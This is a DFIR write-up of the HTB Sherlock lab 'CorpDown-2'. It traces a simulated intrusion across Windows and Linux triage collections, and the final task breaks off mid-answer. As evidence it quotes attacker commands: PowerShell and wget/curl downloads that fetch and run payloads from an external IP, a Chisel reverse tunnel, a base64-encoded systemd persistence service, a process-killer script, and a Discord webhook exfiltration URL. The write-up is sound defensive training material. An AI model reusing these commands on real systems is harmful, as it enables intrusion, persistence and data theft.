---
title: "CorpDown-2"
description: "A security breach was detected on TriDsk-WKS01 shortly after an employee returned from vacation. The TriDsk corporate IR team identified additional anomalous..."
pubDate: 2026-08-26
lang: en
category: writeup
ctf: "HTB Sherlock"
difficulty: "Hard"
tags:
  - "Writeup"
  - "DFIR"
  - "HTB"
  - "Sherlock"
cover: "/images/covers/corpdown-2.png"
---

## 1. Description
* **Given:** triage collections from 3 Windows endpoints collected using `Velociraptor`, and a triage collection from 1 Linux endpoint collected using `CatScale`.
* **Description:** A security breach was detected on TriDsk-WKS01 shortly after an employee returned from vacation. The TriDsk corporate IR team identified additional anomalous activity but prematurely initiated containment and eradication before completing identification, analysis, and scoping, limiting situational awareness. The threat actor observed IR interference and adapted their operations, accelerating lateral movement across the corporate network and leveraging existing persistence. This facilitated backup deletion and large-scale data exfiltration, culminating in a Corp Down scenario that rendered standard restoration procedures ineffective.
* **Hints:**
    * No hint is given.
* **Difficulty:** Hard 

## 2. Investigation
The challenge provides `Velociraptor` triage collections from 3 Windows endpoints (`TriDsk-WKS01`, `DC01`, `FS01`) and a `CatScale` triage collection from the Linux endpoint `APP01`.

![](/images/posts/corpdown-2/pic1.png)

> **Velociraptor Triage Tree**: Data on the Windows endpoints was collected using `Velociraptor`'s `Windows.KapeFiles.Targets` artifact. Each collection generally follows this structure:
> ```text
> |-- <Hostname>
>     |-- results
>         |-- Windows.KapeFiles.Targets%2FAll File Metadata.{csv,json}
>         |-- Windows.KapeFiles.Targets%2FUploads.{csv,json}
>     |-- uploads
>         |-- auto (contains files collected via standard paths such as Event Logs, Registry, Prefetch, and user data)
>         |-- ntfs (contains raw NTFS artifacts read directly, such as $MFT, $LogFile, $UsnJrnl, $Boot, and $Secure)
>     |-- collection metadata files such as client_info.json, collection_context.json, requests.json, uploads.json, and log.json
> ```
>
> The `results` folder holds query results and metadata listings of the collected files, while the actual forensic evidence lives mostly under `uploads`. Drive letters and paths inside the collection are URL-encoded, for example `C:` becomes `C%3A` and `\\.\C:` becomes `%5C%5C.%5CC%3A`.

> **Catscale Triage Tree**: A triage collected with `catscale` typically has the following structure:
> ```text
> |-- catscale_out
>     |-- Docker              (container information and Docker configs)
>     |-- Logs                (system logs, authentication logs, wtmp/btmp/lastlog, and archived log files)
>     |-- Misc                (full filesystem timeline, executable listings, hashes, and webshell scan results)
>     |-- Persistence         (cron jobs, systemd services, and service states)
>     |-- Podman              (container information and Podman configs)
>     |-- Process_and_Network (processes, command lines, file descriptors, sockets, routes, firewall, and SSH artifacts)
>     |-- System_Info         (OS info, hardware, packages, mount points, and key config files)
>     |-- User_Files          (listings and copies of user home directory data)
>     |-- Virsh               (VM information managed by libvirt/virsh)
> ```


### Phase 1: The First Endpoint
#### Task 1:
```text
The threat actor abused an internal communication service between employees and shared a malicious file to facilitate lateral movement within the network. This activity is believed to have originated from TriDsk-WKS02 which was recently compromised. Provide the full path of the file that was downloaded.
```

The description mentions `TriDsk-WKS01` as the first machine where external intrusion activity was spotted, so let's start our investigation there. I opened `TriDsk-WKS01` in `FTK Imager`. This host has 7 users in total: `Abdallah.Kh`, `administrator`, `Default`, `fin01`, `hr01`, `martha`, and `Public`:

![](/images/posts/corpdown-2/pic2.png)

Inside `martha`'s `Downloads` folder, we find a suspicious shortcut file named `TriDsk-OCT-2025_ReleaseNotes_v1.pdf.lnk`:

![](/images/posts/corpdown-2/pic3.png)

We can use `strings` with the `-el` flag to inspect its contents:

```bash
strings -el TriDsk-WKS01-C.3161d89c4b01d28c/uploads/auto/C%3A/Users/martha/Downloads/TriDsk-OCT-2025_ReleaseNotes_v1.pdf.lnk
```

![](/images/posts/corpdown-2/pic4.png)

As we can see, this shortcut is designed to download and immediately execute a suspicious binary named `wctBB85.exe`. Checking `martha\AppData\Local\Temp`, we find this executable along with another file using masquerading named `svchosts.exe` (imitating the legitimate Windows `svchost.exe`), which I'll come back to in a later task:

![](/images/posts/corpdown-2/pic5.png)

![](/images/posts/corpdown-2/pic6.png)

It turns out `wctBB85.exe` is an `Empire` payload. Using `MFTECmd` to parse `TriDsk-WKS01-C.3161d89c4b01d28c\uploads\ntfs\%5C%5C.%5CC%3A\$MFT`, we can see the `.lnk` file was created at `2025-12-26 00:43:26`:

![](/images/posts/corpdown-2/pic7.png)

If we open `Windows PowerShell.evtx` from this endpoint, we see the first PowerShell command executed on `2025-12-26` was `ps` at `00:51:47` (converted from my local UTC+7 to UTC):

![](/images/posts/corpdown-2/pic8.png)

Right after that comes a series of commands: `whoami`, a PowerShell script called `Invoke-ProcessKiller`, a command downloading another file from `http://93.121.68.219:8908/645.exe` to `C:\Users\Public\Music\temp.exe`, `pwd`, `dir`, commands downloading and running `svchosts.exe`, and so on. We also spot a command creating a scheduled task to run `wctBB85.exe`:

```powershell
schtasks /create /sc minute /mo 10 /tn "update" /tr "C:\Users\martha\AppData\Local\Temp\wctBB85.exe"
# Creates a scheduled task named "update" pointing to wctBB85.exe, running every 10 minutes
```

![](/images/posts/corpdown-2/pic9.png)

From here we can piece together the attack chain on `TriDsk-WKS01`, and since every single event happened after the initial shortcut appeared, `TriDsk-OCT-2025_ReleaseNotes_v1.pdf.lnk` is clearly the entry point of this intrusion.

So the answer is: `C:\Users\Martha\Downloads\TriDsk-OCT-2025_ReleaseNotes_v1.pdf.lnk`

#### Task 2
```text
The threat actor downloaded a keylogger to the endpoint to capture user keystrokes. Provide the exact URL used to download the keylogger.
```

Earlier we already saw the next stages of the attack: a PowerShell script called `Invoke-ProcessKiller`, plus the executables `temp.exe` and `svchosts.exe`:

```powershell
powershell -NoProfile -NonInteractive -Command function Invoke-ProcessKiller {
    [CmdletBinding()]
    Param (
        [Parameter(Mandatory = $True, Position = 0)]
        [ValidateNotNullOrEmpty()]
        [String]
        $ProcessName,
        [Parameter(Position = 1)]
        [Int]
        $Sleep = 1,
        [Parameter(Position = 2)]
        [Switch]
        $Silent
    )
    "Invoke-ProcessKiller monitoring for $ProcessName every $Sleep seconds"
    while($true){
        Start-Sleep $Sleep
        Get-Process $ProcessName | % {
            if (-not $Silent) {
                "`n$ProcessName process started, killing..."
            }
            Stop-Process $_.Id -Force
        }
    }
} 
Invoke-ProcessKiller -ProcessName "ssh" -Sleep "1" 
```

What this function does:
* It polls for the process specified in `$ProcessName` (here `ssh`) every `1` second.
* As soon as it sees the process running, it forcefully terminates it using `-Force`.

For the remaining two binaries, we can upload them to [VirusTotal](https://www.virustotal.com/):

![](/images/posts/corpdown-2/pic10.png)

![](/images/posts/corpdown-2/pic11.png)

- `svchosts.exe` is `Chisel` - an open-source tool for tunneling TCP/UDP over HTTP (Port Forwarding), which is the exact technique the attacker uses in the next steps.

- `temp.exe` is the keylogger that captures the user's keystrokes, saves the logged data to a file named `edg698F.dat`, and then exfiltrates it via a `Pastebin` URL. We can also find `edg698F.dat` under `martha\AppData\Local\Temp`, though its contents aren't particularly interesting.

Back to the question: as noted earlier, we can find the commands that downloaded and launched `temp.exe` in `Windows PowerShell.evtx` at `00:57:43` and `01:00:40`:

```powershell
powershell.exe 'iwr "http://93.121.68.219:8908/645.exe" -OutFile "C:\Users\Public\Music\temp.exe"'
powershell -Command C:\Users\Public\Music\temp.exe
```

![](/images/posts/corpdown-2/pic12.png)

![](/images/posts/corpdown-2/pic13.png)

So the answer is: `http://93.121.68.219:8908/645.exe`.

#### Task 3
```text
The threat actor identified and abused a protocol that enabled pivoting to other endpoint within the environment. They used a tool to facilitate further lateral movement abusing this protocol. Find the full command line used to move laterally using port forwarding.
```

As identified above, the tool the attacker used is [Chisel](https://github.com/jpillora/chisel), and the prompt already hints at `Port Forwarding`:
* *Port Forwarding: a networking technique that routes traffic from one IP address and port to another IP address and port.*

Continuing in `Windows PowerShell.evtx`, at `01:31:09`, we see the attacker running `svchosts.exe` to set up `Reverse Port Forwarding`:

![](/images/posts/corpdown-2/pic14.png)

```bash
powershell -Command C:\Users\martha\AppData\Local\Temp\svchosts.exe client --fingerprint YyOMHvo9v7CraOiZmWDmEuRvP6fiIsIeroYRZUqq7f0= 93.121.68.219:8080 R:8000:10.101.1.12:22
```

Here's what this command does:
* Runs Chisel in `client` mode to connect outbound.
* Specifies the server's fingerprint to verify its identity.
* `93.121.68.219:8080` is the attacker's server; the compromised host connects out on port `8080` to blend in and avoid firewall blocks.
* `R:8000:10.101.1.12:22` opens port `8000` on the attacker's server and tunnels traffic back through `martha`'s compromised machine to internal IP `10.101.1.12` on port `22` (SSH).

This also confirms that the protocol being abused is SSH.

So the answer is: `powershell -Command C:\Users\martha\AppData\Local\Temp\svchosts.exe client --fingerprint YyOMHvo9v7CraOiZmWDmEuRvP6fiIsIeroYRZUqq7f0= 93.121.68.219:8080 R:8000:10.101.1.12:22`.

#### Task 4
```text
To force the user to re-enter their credentials for credential harvesting, the threat actor deployed a script that continuously monitors for the execution of the process related to the protocol being abused and immediately terminates it. Provide the process termination time.
```

Now we're at the next stage, where the attacker is preparing to pivot to `10.101.1.12` over SSH. Earlier we already found the script used to monitor and kill running SSH processes, which matches the prompt's description.

This one is pretty tricky. The first thing I did was run Eric Zimmerman's `PECmd` to parse the `.pf` files on `TriDsk-WKS01` and filter for `ssh.exe`:

![](/images/posts/corpdown-2/pic15.png)

Note that `Invoke-ProcessKiller` was deployed at `00:52:47`, and Prefetch only shows `ssh.exe` running once after that at `01:09:08`. Since the script kills the process as soon as it spots it, I tried submitting `01:09:08` and a few nearby timestamps, none of which worked.

The catch here is that this Windows endpoint doesn't have process termination auditing enabled, so there's no Event ID `4689` logging the exact time `ssh.exe` was killed. And Prefetch only tells us when a program was launched, not when it ended. So we need to look at the other end of the SSH connection and check when the server saw the session drop.

From `TriDsk-WKS01`'s `client_info.json`, we know its IP is `10.101.2.7`. On `APP01`, the `sudo -V` output collected by CatScale shows its local IP is `10.101.1.12` - the exact IP and SSH port Chisel forwarded traffic to in Task 3:

```text
TriDsk-WKS01 (10.101.2.7) -- SSH --> APP01 (10.101.1.12:22)
```

![](/images/posts/corpdown-2/pic16.png)

Inside `catscale_out\Logs`, there's an archive named `app01-20251226-1001-var-log.tar.gz`. Extracting it gives us the entire `/var/log` directory from `APP01`, including the persistent systemd journal and `wtmp`:

> **/var/log/journal/**: stores binary persistent journals created by `systemd-journald`. These journals record kernel, service, and user session events across reboots and can be queried with `journalctl`, including offline collections via `--directory`. You can read more about it [here](https://www.freedesktop.org/software/systemd/man/latest/systemd-journald.service.html).

> **wtmp**: a binary database recording login/logout history, session durations, and reboots/shutdowns. The `last` command reads this file to display the user, terminal, source host, and session timeframe. You can read more about wtmp [here](https://man7.org/linux/man-pages/man5/utmp.5.html).

So we can query the journal for `sshd` events on `2025-12-26` starting from when the attacker ran the script:

```bash
journalctl --directory=var/log/journal  _COMM=sshd --since='2025-12-26 00:52:47 UTC'
```

The output shows `APP01` closing `dev01@tridsk.local`'s SSH session just a few seconds after `Invoke-ProcessKiller` was launched:

![](/images/posts/corpdown-2/pic17.png)

```text
Dec 26 00:52:51 app01.tridsk.local sshd[34167]: pam_unix(sshd:session): session closed for user dev01@tridsk.local
```

We can also double-check with `wtmp`, since CatScale already saved the `last` output in `catscale_out/Logs/app01-20251226-1001-last-wtmp.txt`:

![](/images/posts/corpdown-2/pic18.png)

```text
dev01@Tr pts/0  10.101.2.7  Fri Dec 26 02:48:05 2025 - Fri Dec 26 02:52:51 2025  (00:04)
```

Keep in mind that this is in the victim machine's local time, which we can correlate with earlier timestamps to determine the timezone offset and convert to UTC.

An important thing to note is that this wasn't the attacker's lateral movement yet - it was a legitimate SSH session that `dev01` already had open from `TriDsk-WKS01` to `APP01`. When `Invoke-ProcessKiller` on WKS01 spotted and killed `ssh.exe`, the TCP connection dropped, so `sshd` on `APP01` logged the session closing at `00:52:51`. That forced the user to reconnect and re-enter their password, setting up the next stage of the attack.

So the answer is: `2025-12-26 00:52:51`

#### Task 5
```text
Identify the time interval (in milliseconds) that the keylogger waits before sending captured data to the server.
```

As we found earlier, the keylogger is `temp.exe`, located in `Public\Music` on `TriDsk-WKS01`. To reverse engineer it, I loaded it into `IDA`. First, let's locate the function calling outbound network APIs - here I found `sub_140001680`:

![](/images/posts/corpdown-2/pic19.png)

This function handles sending data over the Internet, and it's called by `sub_1400023D0`:

![](/images/posts/corpdown-2/pic20.png)

`sub_1400023D0` processes a raw Pastebin URL (`https://pastebin.com/raw/vt8yt1pH`) through `sub_1400064A0` and passes the result to `sub_140001680` to send the data out. `sub_1400023D0` itself is called from `main` whenever the following `if` condition is met:

![](/images/posts/corpdown-2/pic21.png)

```c
if ( clock() - v63 >= 1200000 )
    {
      sub_1400023D0();
      v63 = clock();
    }
```

Here `v63` is initialized to `clock()` at the start of the function. That means the keylogger waits `1200000` milliseconds from when it starts before transmitting the captured keystrokes.

So the answer is: `1200000`.

#### Task 6
```text
The keylogger exfiltrated captured data to a remote server. Provide the full destination URL.
```

In the previous step we pulled out a Pastebin URL, but that's just a raw paste hosting the config, not the actual destination server. Opening that Pastebin URL in a browser reveals the real target:

![](/images/posts/corpdown-2/pic22.png)

The attacker's exfiltration endpoint is a Discord webhook, which lines up with what `VirusTotal` showed when we uploaded the binary.

So the answer is: `https://discord.com/api/webhooks/1452445434894221455/pKIO5TZGrGL7KaWLb_H03S61nI9OcRe_UKvEHhOBgG507IyprUxzYzBSOyTj46c2AVCY`

### Phase 2: The Second Endpoint
#### Task 7
```text
After harvesting credentials, the threat actor moved laterally to another endpoint. When did they successfully authenticate to the new endpoint?
```

From Tasks 3 and 4, we already know the next endpoint is `APP01` (`10.101.1.12`) and the account connecting via SSH from `TriDsk-WKS01` is `dev01@TriDsk.local`. So we can reuse the same `journalctl` command on `var/log/journal` to inspect `sshd` events:

```bash
journalctl --directory=var/log/journal  _COMM=sshd --since='2025-12-26 00:52:47 UTC'
```

This gives us the following sequence of events:

```text
Dec 26 01:09:26 app01.tridsk.local sshd[34932]: pam_sss(sshd:auth): authentication success; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.101.2.7 user=dev01@tridsk.local
Dec 26 01:09:27 app01.tridsk.local sshd[34932]: Accepted password for dev01@tridsk.local from 10.101.2.7 port 50309 ssh2
Dec 26 01:09:27 app01.tridsk.local sshd[34932]: pam_unix(sshd:session): session opened for user dev01@tridsk.local(uid=1751201214) by (uid=0)
Dec 26 01:32:59 app01.tridsk.local sshd[35151]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.101.2.7  user=dev01@tridsk.local
Dec 26 01:33:02 app01.tridsk.local sshd[35151]: pam_sss(sshd:auth): authentication success; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.101.2.7 user=dev01@tridsk.local
Dec 26 01:33:03 app01.tridsk.local sshd[35151]: Accepted password for dev01@tridsk.local from 10.101.2.7 port 50922 ssh2
Dec 26 01:33:03 app01.tridsk.local sshd[35151]: pam_unix(sshd:session): session opened for user dev01@tridsk.local(uid=1751201214) by (uid=0)
```

![](/images/posts/corpdown-2/pic23.png)

We can see two successful SSH logins after the process-killer script was deployed: one at `01:09:27` and another at `01:33:03`. The earlier one was the victim reconnecting so the keylogger could grab their credentials, and the second one is the attacker logging in with those stolen credentials.

Also, even though PAM logged `authentication success` at `01:33:02`, the SSH server actually accepted the password and opened the session at `01:33:03`, so that's the timestamp we want.

So the answer is: `2025-12-26 01:33:03`

#### Task 8
```text
After moving laterally to the second system, the threat actor downloaded two malicious executables. When was the second executable file downloaded?
```

To see what two files were downloaded, let's check `dev01@TriDsk.local`'s bash history inside `catscale_out/User_Files/hidden-user-home-dir.tar.gz`. Extracting it gives us `/home` and `/root`. Reading `.bash_history` under `/home/dev01@TriDsk.local`, we see two commands pulling payloads from the same attacker server:

```bash
wget http://93.121.68.219:8908/b22 -O /tmp/bash
chmod +x bash
./bash

wget http://93.121.68.219:8908/b21 -O /tmp/sh
chmod +x sh
./sh &
```

![](/images/posts/corpdown-2/pic24.png)

That tells us the second executable is `/tmp/sh`. Since bash history doesn't record timestamps here, we cross-reference it against CatScale's full filesystem timeline in `catscale_out/Misc/app01-20251226-1001-full-timeline.csv`:

![](/images/posts/corpdown-2/pic25.png)

The timestamps in the timeline include a `+0200` offset, so converting to UTC gives us `2025-12-26 01:50:20`.

So the answer is: `2025-12-26 01:50:20`

#### Task 9
```text
The threat actor established persistence on this newly compromised endpoint after successfully escalating privileges. What is the full command that is executed as part of the persistence mechanism?
```

In Task 8, `/tmp/sh` was downloaded and executed by `dev01@TriDsk.local`. Looking at CatScale's process snapshot, this process is still running as `UID 0`, `GID 0` with parent PID 1, which means the payload managed to get `root` privileges. So it's almost certainly what set up persistence after privilege escalation:

![](/images/posts/corpdown-2/pic26.png)

Next, I checked `catscale_out/Persistence`. Inside `app01-20251226-1001-persistence-systemdlist.txt`, there's a suspicious systemd service called `systemd-journald-helper.service`. Both its name and description mimic a legitimate system component, but its `ExecStart` runs a Base64-encoded command via Bash:

```ini
[Unit]
Description=System Journal Helper Service
After=network.target

[Service]
Type=simple
ExecStart=/bin/bash -c "echo 'Y3VybCAtZnNTTCBodHRwOi8vOTMuMTIxLjY4LjIxOTo4OTA4L3VwZGF0MyAtbyAvZGV2L3NobS8udXBkJiYgY2htb2QgK3ggL2Rldi9zaG0vLnVwZCYmIC9kZXYvc2htLy51cGQ=' | base64 -d | bash"
Restart=always
RestartSec=60

[Install]
WantedBy=multi-user.target
```

![](/images/posts/corpdown-2/pic27.png)

The attacker also set `Restart=always` so the service relaunches automatically if the payload exits. Let's decode the Base64 string:

```bash
echo 'Y3VybCAtZnNTTCBodHRwOi8vOTMuMTIxLjY4LjIxOTo4OTA4L3VwZGF0MyAtbyAvZGV2L3NobS8udXBkJiYgY2htb2QgK3ggL2Rldi9zaG0vLnVwZCYmIC9kZXYvc2htLy51cGQ=' | base64 -d
```

This reveals the actual command executed by the persistence mechanism:

![](/images/posts/corpdown-2/pic28.png)

```bash
curl -fsSL http://93.121.68.219:8908/updat3 -o /dev/shm/.upd&& chmod +x /dev/shm/.upd&& /dev/shm/.upd
```

It downloads `updat3` into a hidden file `/dev/shm/.upd`, marks it executable, and runs it.

So the answer is: `curl -fsSL http://93.121.68.219:8908/updat3 -o /dev/shm/.upd&& chmod +x /dev/shm/.upd&& /dev/shm/.upd`

#### Task 10
```text
Determine the total dwell time, in minutes, that the threat actor spent on the second endpoint.
```

To calculate the dwell time on `APP01`, we use the start and end times of the attacker's SSH session from Task 7, which started at `01:33:03 UTC`. Now we just need to find when that session ended. Using the same `journalctl` query, we see two SSH sessions closing after the attacker logged in: one at `05:23:28` and another at `07:42:04`:

![](/images/posts/corpdown-2/pic29.png)

Sure, we could just try one and guess, but is there a way to be 100% certain without guessing? We can check the exact session ID assigned to the attacker's login by querying the journal without restricting to `_COMM=sshd`, since `systemd` is what tracks and numbers login sessions. Let's filter around the attacker's SSH login time:

```bash
journalctl --directory=var/log/journal --since='2025-12-26 01:33:02 UTC' --until='2025-12-26 01:33:05 UTC' | grep dev01
```

![](/images/posts/corpdown-2/pic30.png)

```text
Dec 26 01:33:03 app01.tridsk.local systemd[1]: Started Session 55 of User dev01@TriDsk.local.
Dec 26 01:33:03 app01.tridsk.local systemd-logind[1073]: New session 55 of user dev01@TriDsk.local.
```

Now we just check which of those two timestamps corresponds to Session 55 closing:

![](/images/posts/corpdown-2/pic31.png)

```text
Dec 26 05:23:28 app01.tridsk.local systemd-logind[35821]: Session 55 logged out. Waiting for processes to exit.
```

Alternatively, checking `wtmp` confirms the exact same session from `10.101.2.7` lasted `3 hours, 50 minutes, and 25 seconds`. Converting that to minutes gives `13825 / 60 = 230.416666...`, which rounds to `230.42`.

So the answer is: `230.42`

### Phase 3: The Third Endpoint
#### Task 11 & Task 12
```text
The threat actor performed lateral movement from Second Compromised Endpoint to another endpoint. Which alternative user account was used to access the target endpoint?
```

```text
The threat actor obtained initial access on third machine by downloading and executing a malicious executable. Provide the full command used to execute the malicious file.
```

In Task 10, we established that the attacker's SSH session on `APP01` was active from `2025-12-26 01:33:03 UTC` to `05:23:28 UTC`. So to find the next target, let's check the remaining Windows endpoints for network logons originating from `APP01`'s IP (`10.101.1.12`).

Filtering `Security.evtx` on `DC01` for Event ID `4624` (successful logons), the first NTLM authentication from `APP01` using the `filesrv_admin` account shows up at `2025-12-26 02:04:41 UTC`. Looking at the surrounding events, we also see Event ID `4776` confirming the Domain Controller validated `FileSrv_Admin`'s credentials, and Event ID `4672` showing special privileges assigned to the logon:

![](/images/posts/corpdown-2/pic32.png)

![](/images/posts/corpdown-2/pic33.png)

Still, that alone isn't quite enough to be 100% sure this is our target account, so let's dig a bit further. From Task 12, we know the attacker downloaded and executed a malicious file on the third endpoint. Checking `Windows PowerShell.evtx` on `DC01`, at `02:16:12 UTC` and `02:21:55 UTC`, we spot the attacker pulling a payload from the Internet:

![](/images/posts/corpdown-2/pic34.png)

![](/images/posts/corpdown-2/pic35.png)

```powershell
powershell -nop -exec bypass -enc SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAALQBVAHIAaQAgACIAaAB0AHQAcAA6AC8ALwA5ADMALgAxADIAMQAuADYAOAAuADIAMQA5ADoAMQAyADkAMAAvAHQALgBlAHgAZQAiACAALQBPAHUAdABGAGkAbABlACAAIgAkAGUAbgB2ADoAdABlAG0AcABcAHUAcABkAGEAdABlAC4AZQB4AGUAIgA=
# Decoded base64: Invoke-WebRequest -Uri "http://93.121.68.219:1290/t.exe" -OutFile "$env:temp\update.exe"

powershell -nop -exec bypass -enc SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAALQBVAHIAaQAgACIAaAB0AHQAcAA6AC8ALwA5ADMALgAxADIAMQAuADYAOAAuADIAMQA5ADoAMQAyADkAMAAvAHQALgBlAHgAZQAiACAALQBPAHUAdABGAGkAbABlACAAIgBDADoAXABVAHMAZQByAHMAXABBAGQAbQBpAG4AaQBzAHQAcgBhAHQAbwByAFwATQB1AHMAaQBjAFwAdQBwAGQAYQB0AGUALgBlAHgAZQAiAA==
# Decoded base64: Invoke-WebRequest -Uri "http://93.121.68.219:1290/t.exe" -OutFile "C:\Users\Administrator\Music\update.exe"
```

The attacker downloaded the same executable into two different directories, and at `02:22:51 UTC` they went ahead and ran the second one:

![](/images/posts/corpdown-2/pic36.png)

```powershell
powershell -c Start-Process C:\Users\Administrator\Music\update.exe
```

So the answer to Task 11 is: `FileSrv_Admin`

And the answer to Task 12 is: `powershell -c Start-Process C:\Users\Administrator\Music\update.exe`

#### Task 13
```text
What is the full file path associated with the malicious service created on the third compromised endpoint?
```

To look for newly created services on `DC01`, let's check `System.evtx` and filter for Event ID `7045`, which `Service Control Manager` logs whenever a new service is installed.

At `2025-12-26 03:33:44 UTC`, we spot a suspicious service with a random name, `f94c290`. It's configured to run as `LocalSystem`, and its `ImagePath` points to an executable of the same name over the `ADMIN$` administrative share on the loopback address `127.0.0.1`:

```text
Log Name:      System
Source:        Service Control Manager
Event ID:      7045
TimeCreated:   2025-12-26T03:33:44.614234Z
Computer:      DC01.TriDsk.local
Security ID:   S-1-5-21-2338307016-1977004272-3036568200-1212

Service Name:  f94c290
Image Path:    \\127.0.0.1\ADMIN$\f94c290.exe
Service Type:  user mode service
Start Type:    demand start
Service Account: LocalSystem
```

![](/images/posts/corpdown-2/pic37.png)

The SID in this event matches `FileSrv_Admin` from Task 11. The random service/binary name, execution via the `ADMIN$` share, and `LocalSystem` privileges (followed about a second later by Event `7034` showing the service terminated unexpectedly) are textbook indicators of a temporary service created by an attacker to run a payload.

So the answer is: `\\127.0.0.1\ADMIN$\f94c290.exe`

#### Task 14
```text
When was Windows Defender real-time protection disabled on the endpoint?
```

This one is pretty straightforward: checking `Microsoft-Windows-Windows Defender/Operational.evtx` on `DC01`, the latest event is Event ID `5001`, which logs that real-time protection was disabled:

![](/images/posts/corpdown-2/pic38.png)

So the answer is: `2025-12-26 02:48:44`

#### Task 15
```text
The threat actor created a new user account and added it to the 'Domain Admins' group. What is the name of the user account?
```

Continuing with `DC01`'s `Security.evtx`, let's filter for account management events. At `2025-12-26 03:43:16 UTC`, Event ID `4720` records a new domain account named `s1rx` with SID `S-1-5-21-2338307016-1977004272-3036568200-1231`:

```text
Event ID:          4720
TimeCreated:       2025-12-26T03:43:16.454780Z
TargetUserName:    s1rx
TargetDomainName:  TRIDSK
TargetSid:         S-1-5-21-2338307016-1977004272-3036568200-1231
SubjectUserName:   DC01$
```

![](/images/posts/corpdown-2/pic39.png)

About 39 seconds later, Event ID `4728` shows that exact SID being added to the `Domain Admins` global security group, with `MemberName` confirming `CN=s1rx,CN=Users,DC=TriDsk,DC=local`:

![](/images/posts/corpdown-2/pic40.png)

So the answer is: `s1rx`

### Phase 4: The Fourth Endpoint
#### Task 16
```text
The threat actor attempted to enable the RDP protocol on the endpoint but failed in doing so. They then moved laterally to another endpoint and successfully enabled RDP for remote access. When was RDP enabled?
```

> **RDP (Remote Desktop Protocol)**: Microsoft's remote desktop protocol that lets users interact with a Windows machine's GUI, keyboard, and mouse over the network. It typically listens on TCP/UDP port `3389`, and on Windows it only accepts connections once Remote Desktop Services, the listener, and the corresponding firewall rules are enabled.

That leaves only one endpoint left, which is also the fourth machine the attacker pivoted to: `FS01`. In `FS01`'s `Microsoft-Windows-Windows Firewall With Advanced Security/Firewall.evtx`, at `2025-12-26 04:14:10 UTC`, we see a series of Event ID `2005` entries showing Remote Desktop firewall rules being modified and switched to `Active: 1`.

The two key rules, `Remote Desktop - User Mode (UDP-In)` and `Remote Desktop - User Mode (TCP-In)`, were both updated. Notice that `ModifyingUser` carries `s1rx`'s SID, and `ModifyingApplication` is `C:\Windows\System32\wbem\WmiPrvSE.exe`:

![](/images/posts/corpdown-2/pic41.png)

![](/images/posts/corpdown-2/pic42.png)

Right after that, Event `7036` in `System.evtx` shows `Remote Desktop Services` entering the `running` state, and the earliest events in `Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational.evtx` start at `2025-12-26 04:14:11 UTC`, confirming RDP was enabled at the timestamp recorded in the Firewall log:

![](/images/posts/corpdown-2/pic43.png)

So the answer is: `2025-12-26 04:14:10`

#### Task 17
```text
After Enabling RDP on the fourth endpoint, when did the attacker successfully log in via RDP using the backdoor account?
```

In `Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational.evtx`, Event `1149` at `04:22:54 UTC` shows `s1rx` passing RDP authentication from source IP `10.101.1.10`. However, that wasn't the right answer - probably because `1149` only logs the initial authentication step before Windows actually creates the logon session, rather than the full `successfully logged in` moment the question asks for.

Switching to `Security.evtx`, let's look for Event ID `4624` with `LogonType: 10` (RemoteInteractive/RDP). At `2025-12-26 04:23:02 UTC`, Windows logs a successful RDP logon for `TRIDSK\s1rx` from `10.101.1.10`:

![](/images/posts/corpdown-2/pic44.png)

Immediately afterward, Event `4672` assigns special privileges to the session, confirming the attacker didn't just authenticate but actually landed in an active RDP session.

So the answer is: `2025-12-26 04:23:02`

#### Task 18
```text
The threat actor identified an application used by the IT team, installed it using the installer file already on the system and abused it for data exfiltration. What is the application name and version?
```

Let's check `Application.evtx` on `FS01`. There's an Event `1040` at `04:37:51 UTC` showing the account with `s1rx`'s SID launching an existing installer at `S:\Shares\IT\WinSCP-6.5.3.msi`:

![](/images/posts/corpdown-2/pic45.png)

Then at `04:38:03 UTC`, Event `11707` confirms that `WinSCP` finished installing successfully. Event `1033` at the same timestamp gives us the exact product metadata: `WinSCP`, version `6.5.3`:

![](/images/posts/corpdown-2/pic46.png)

> **WinSCP**: an open-source file transfer client for Windows supporting SFTP, SCP, FTP, WebDAV, and S3. It can transfer files via GUI or command line, and it can save hostnames, usernames, local/remote directories, and credentials per session in the user's registry. You can read more about WinSCP [here](https://winscp.net/eng/docs/introduction).

So the answer is: `WinSCP 6.5.3`

#### Task 19
```text
What was the full file path of the staged data that the threat actor later exfiltrated?
```

In Task 18, we found that the attacker installed and used `WinSCP` under the `s1rx` account. Since WinSCP stores its configuration and session history per user, we can inspect `C:\Users\s1rx\NTUSER.DAT`.

Under `Software\Martin Prikryl\WinSCP 2\Sessions\s1rx@93.121.68.219`, `LocalDirectory` is set to `C:\Users\Public\Downloads`, while `RemoteDirectory` is `/home/s1rx`. That gives us the local staging folder the attacker browsed in WinSCP, though not the exact filename yet:

![](/images/posts/corpdown-2/pic47.png)

However, inside the same hive we also see `Software\7-Zip`, which suggests the attacker used 7-Zip to archive the stolen data. Under `Software\7-Zip\Compression`, there's an `ArchiveName` pointing to `S:\Shares\Backup.7z`:

![](/images/posts/corpdown-2/pic48.png)

This confirms the attacker worked with an archive named `Backup.7z`. Putting the two clues together points to `Backup.7z` inside `C:\Users\Public\Downloads`, but we still want filesystem evidence to prove `Backup.7z` actually ended up there.

Next, let's parse `$UsnJrnl:$J` from `FS01` and filter for `Backup.7z`. The journal shows the file was originally created in `C:\Users\s1rx\Documents`, and then at `04:46:07 UTC` we see its final rename record:

![](/images/posts/corpdown-2/pic49.png)

![](/images/posts/corpdown-2/pic50.png)

Notice that the `FileReferenceNumber` stays the same across both records, proving it's the exact same file being moved rather than two separate files with the same name. The `RenameNewName` record also confirms our WinSCP registry hypothesis: `Backup.7z` was moved into `C:\Users\Public\Downloads` before being uploaded out.

So the answer is: `C:\Users\Public\Downloads\Backup.7z`

#### Task 20
```text
What username and password did the threat actor use to authenticate to the external exfiltration server?
```

As mentioned above, WinSCP stores saved sessions per user in `NTUSER.DAT` under `Software\Martin Prikryl\WinSCP 2\Sessions`. In `s1rx`'s hive, we find the `s1rx@93.121.68.219` session with these values:

```text
Key:      Software\Martin Prikryl\WinSCP 2\Sessions\s1rx@93.121.68.219
HostName: 93.121.68.219
UserName: s1rx
